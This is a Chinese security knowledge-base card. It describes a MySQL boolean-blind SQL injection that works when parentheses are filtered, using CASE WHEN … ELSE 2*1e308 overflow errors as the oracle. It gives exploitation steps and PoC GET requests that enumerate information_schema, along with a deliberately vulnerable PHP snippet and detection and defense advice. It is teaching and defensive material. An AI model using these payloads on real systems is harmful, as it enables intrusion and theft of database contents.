---
id: web-generic-sqli-paren-filter-case-when-double-overflow-boolean-blind
title: 小括号被过滤无函数可用时的 UNION 布尔盲注：CASE WHEN 条件 THEN 0 ELSE 2*1e308 END 以 DOUBLE 溢出报错作 false 分支
type: scenario
domain: web
path: web/generic/sqli
technique: paren-filter-case-when-double-overflow-boolean-blind
tags:
- sqli
- mysql
- blind
- boolean-blind
- error-oracle
- case-when
- overflow
- union
- waf-bypass
- payload-construction
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:04:25+08:00'
  notes: 已对照原文与截图核对：() 全局替换为 []（img/05 搜索框 user[]、img/12 user() 变 user[] 报错页面空）、order by 4 有输出/order by 5 无输出（img/09-10）、union select 1,@version,3,4 无括号系统变量成功（img/11）、case when 1 like 1 then 0 else 2*1e308 end 有输出而 2 like 1 报错无输出（img/13-14）、case when schema_name like 'inform%' then 0 else 2*1e308 end,4 from information_schema.schemata limit 0,1 成功（img/15-17）均与原文一致；php/PDO 模拟代码与响应 oracle（成功且有行才输出 studio_one_hour_pageview_ 标记）与原文一致；ERROR 1690 为 MySQL 对 2*1e308 的实际行为，属合理补充。dedup 复跑仅命中自身（trigram 1.0），related 括号过滤笛卡尔积时间盲注为不同链。无来源 URL/文章 ID/比赛名泄漏；原文无受影响版本声明，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-paren-filter-case-when-double-overflow-boolean-blind/
draft: false
kb_aliases:
- 2*1e308 溢出盲注
- 括号被过滤 SQL 盲注
- 函数不可用 union case when 盲注
- CASE WHEN THEN 0 ELSE 2*1e308
- 无函数布尔盲注
- paren filter case when blind
- 无括号 SQL 盲注
---

## 一句话结论

当注入点把 `(` `)` 全局替换成 `[` `]`、导致所有函数调用（`sleep()`、`if()`、`substr()`、`database()`、`user()` 等）都写不出来时，仍可用 `union select` 配合 `case when <条件> then 0 else 2*1e308 end` 做布尔盲注：条件真返回 0（查询成功、页面照常输出），条件假时 `2*1e308` 超出 MySQL DOUBLE 上限触发 `ERROR 1690 DOUBLE value is out of range`（查询失败、页面无输出）；条件用 `like` 等中缀运算符写、数据源用 `from information_schema.schemata limit 0,1` 或 `@version` 这类无需圆括号的写法，即可在“没有函数可用”的限制下逐字符注出数据。

## 原理

- **过滤形态与后果**：后端把参数里的 `(` 和 `)` 用 `str_replace` 全局换成 `[` 和 `]`，注入后的 SQL 形如 `select * from test where id = <输入>`；任何 `func(...)` 调用都会被写成 `func[...]` 而报语法错误，`sleep`/`if`/`substr`/`ascii`/`extractvalue`/`database()` 等常用函数与 sqlmap 依赖括号的 payload 全部失效。
- **无函数的条件表达式仍可写**：`CASE WHEN <expr> THEN <a> ELSE <b> END`、`UNION SELECT`、`LIKE`、`=`/`>`/`BETWEEN`、`LIMIT`、`FROM information_schema.schemata` 都是语句级或运算符级语法，不需要圆括号；MySQL 系统/用户变量 `@version` 直接以 `@version` 写在列位即可取版本（不必写 `version()`）。
- **为什么用 `2*1e308`**：`1e308` 是 DOUBLE 字面量（约 1.0e308，合法上限约 1.797e308），乘以 2 得 2e308 超出 DOUBLE 范围，MySQL 在执行期抛 `ERROR 1690 (22003): DOUBLE value is out of range in '(2 * 1e308)'`，整条语句失败；而 `THEN 0` 分支不报错。`2*1e308` 只含数字、`*` 与字母 `e`，没有任何圆括号，不受 `()`→`[]` 过滤影响；`CASE WHEN ... LIKE ...` 同样无括号。
- **为什么必须与 UNION 配合用报错做 false 分支**：`union select 1,2,case when <条件> then 0 else 2*1e308 end,4 from information_schema.schemata limit 0,1` 的 union 结果行始终存在，无法靠 `and 1=2` 让某行消失；要让“条件假”在响应上表现为无结果，只能让整条语句在条件假时执行出错（`2*1e308` 溢出），使查询失败、`fetch` 不到行。
- **数据如何进入条件**：`from information_schema.schemata limit 0,1` 把被比较的列 `schema_name` 带进 case 条件，如 `case when schema_name like 'inform%' then 0 else 2*1e308 end`；一次请求即可判断该行库名前缀，换 `limit 0,N` 切换行、换 `like 'c%'` 逐字符爆破。
- **响应 oracle**：应用在查询成功且 `fetch` 到行时输出原有访问记录内容（原文示例 `studio_one_hour_pageview_<id>_53aa...`）；SQL 报错时 `query` 失败（PDO 默认 silent 模式返回 false，`@$query->fetch()` 被抑制后 `$res` 为空）或页面空白，只剩 SQL/输入回显。于是“页面有无该输出”就是 1 bit 布尔信号。
- **前置列数探测**：先用 `order by N` 测列数（原文 `order by 4` 有输出、`order by 5` 无输出 → 4 列），再构造 4 列 `union select`。
- **为什么 sqlmap 测不出**：sqlmap 的检测/利用 payload 依赖函数与括号（`SLEEP()`、`IF()`、`SUBSTR()` 等），经 `()`→`[]` 替换后成为语法错误；其启发式只看到“参数动态”而所有测试失败，最终报 not injectable。手工改造成无括号的 union + case when 后即可正常盲注。

## 触发条件

- 存在数字型（或可闭合的）SQL 注入点，后端对输入做了 `(`→`[`、`)`→`]` 之类括号替换，函数调用不可用。
- 数据库为 MySQL（依赖 DOUBLE 字面量溢出报 1690 与 `information_schema`）；`union`、`select`、`from`、`information_schema`、`like`、`limit`、`case when` 等关键字未被 WAF 拦。
- “查询成功且有行”与“SQL 报错/无行”的响应可区分（页面输出依赖 `fetch` 到行，如访问统计 +1 后输出 marker；或两类页面/状态码不同）。
- 注入字符串长度足够容纳 union + case when payload（或可通过其他参数拼接）。

## 利用步骤

1. 确认过滤：提交 `user()` 等函数观察是否被变成 `user[]`，确认 `()` 被替换、函数不可用；同时确认页面在查询成功/失败时的响应差异。
2. 测列数：`id=1 order by 4` 有输出，`id=1 order by 5` 无输出（4 列）。
3. 校准 oracle：`id=-1 union select 1,2,case when 1 like 1 then 0 else 2*1e308 end,4` 有输出（真）；条件换成 `2 like 1` 则无输出（假，SQL 报错）。
4. 枚举库名：把条件改成 `schema_name like 'inform%'` 并加 `from information_schema.schemata limit 0,1`；输出存在即前缀匹配成立，逐字符换 `like '前缀%'` 爆破。
5. 写脚本按同一模板（改 `limit 0,N` 换行、改 `like '前缀%'` 逐字符）枚举 `information_schema.tables`/`columns` 与业务数据；可用 `union select 1,@version,3,4` 这种无括号系统变量列位辅助确认版本。

## PoC

```text
# 过滤模拟：id 输入中的 ( ) 被替换为 [ ]
GET /test/sqlTest.php?id=1 order by 4   -> 有输出（4 列）
GET /test/sqlTest.php?id=1 order by 5   -> 无输出

# 无括号条件为真：查询成功，页面输出
GET /test/sqlTest.php?id=-1 union select 1,2,case when 1 like 1 then 0 else 2*1e308 end,4

# 无括号条件为假：2*1e308 溢出，SQL 报错，页面无输出
GET /test/sqlTest.php?id=-1 union select 1,2,case when 2 like 1 then 0 else 2*1e308 end,4

# 无括号系统变量取版本（不必写 version()）
GET /test/sqlTest.php?id=-1 union select 1,@version,3,4

# 布尔盲注库名前缀（页面有输出 = 前缀匹配成立）
GET /test/sqlTest.php?id=-1 union select 1,2,case when schema_name like 'inform%' then 0 else 2*1e308 end,4 from information_schema.schemata limit 0,1
```

```php
// 原文本地复现的响应差异机理（节选）
$id = str_replace("(", "[", $id);
$id = str_replace(")", "]", $id);
$sql = 'select * from test where id = ' . $id;   // 直接拼接
$query = $pdo->query($sql);                        // 报错时 query 返回 false
$res = @$query->fetch();                           // 失败被 @ 抑制 → 无行
if ($res) { echo 'studio_one_hour_pageview_' . $id . '_...'; }  // 成功且有行才输出
```

## 变体与关联

- 同为“小括号被过滤、函数不可用”的时间盲注路线：用多表 JOIN 让条件成立时展开笛卡尔积产生延时，见 [[web-generic-sqli-paren-filter-cartesian-union-where-blind]]；本卡不用计时、靠 `2*1e308` 执行期报错做布尔/错误 oracle，PoC 与判定方式不同。
- 运行时错误作为条件化布尔 oracle 的通用总结（`exp(710)`/`pow`/`cot` 溢出、floor(rand) 分组、空间函数、多行子查询）见 [[web-generic-sqli-runtime-error-blind-oracle-exp-spatial-floor-subquery]]；本卡是该思路中**不用任何函数、只用算术字面量 `2*1e308` 溢出**、专为括号被过滤场景改造的版本。
- 信息函数被禁时用 `@@datadir` 系统变量 + 除零 oracle 的版本见 [[web-generic-sqli-function-blocked-datadir-division-boolean-blind]]；本卡用 `@version` 列位与 `case when schema_name like ...` 直接读 information_schema，不含除法。
- 条件也可用 `REGEXP`、`=`、`BETWEEN` 等中缀写法；`2*1e308` 亦可换 `1e308*2` 等无函数溢出字面量（取决于 MySQL 版本）。
- 若 `like` 被拦，可换 `REGEXP BINARY '^前缀'` 或 `=`/`>` 比较；若 `case when` 被拦，可考虑 `union select` 中直接用算术表达式（如 `(条件)*1e308+1e308`）放大溢出——同样不含 `()`。

## 检测与防御

- **根本修复**：参数化查询/预处理语句，数字型参数强转 int；不要用 `str_replace('(', '[')` 这类字符替换做安全过滤。
- **WAF/语法级检测**：参数中出现 `case when`、`1e308`、`union select`、`information_schema`、`@version`、`order by` 等组合即告警；括号替换不等于安全，SQL 日志里仍能看到 `2*1e308` 与 `union`。
- **最小权限**：数据库账号仅授予业务表所需权限，限制 `information_schema` 读取与 `union` 滥用风险。
- **响应统一**：查询出错与正常均返回统一页面/状态码，避免“有行/报错”形成可分辨差异；错误详情只写服务端日志。
- **检测**：同一参数高频请求且 `like '前缀%'` 前缀逐渐增长（盲注特征）；`order by` 递增探测；单 IP 短时间大量 `union select ... case when` 请求。
